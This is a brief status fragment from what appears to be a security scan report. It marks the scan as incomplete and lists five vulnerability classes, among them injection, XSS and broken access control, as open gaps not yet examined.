- **Completeness**: in_progress. Incomplete scan (in_progress): the absence of a finding does not mean the target is clean; unexamined classes and open gaps were not covered.
- Ledger entries: 5, open gaps: 5
- unrecorded_risk_class authentication bypass
- unrecorded_risk_class broken access control
- unrecorded_risk_class injection
- unrecorded_risk_class sensitive data exposure
- unrecorded_risk_class xss

